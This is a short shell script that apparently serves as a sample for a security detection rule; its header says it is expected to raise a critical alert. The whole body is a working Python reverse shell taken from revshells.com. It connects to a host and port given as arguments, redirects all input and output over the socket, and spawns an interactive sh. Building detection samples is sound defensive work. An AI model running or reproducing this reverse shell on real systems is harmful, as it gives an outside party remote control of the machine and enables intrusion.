#!/bin/sh
# @file python-pty-spawn.sh
# @brief Python copies the connection over its own descriptors and starts sh in a pseudo-terminal.
# @author Santiago Caicedo
#
# source: revshells.com, Python3 #1
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: critical

exec python3 -c 'import socket,os,pty,sys;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((sys.argv[1],int(sys.argv[2])));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("sh")' "$1" "$2"
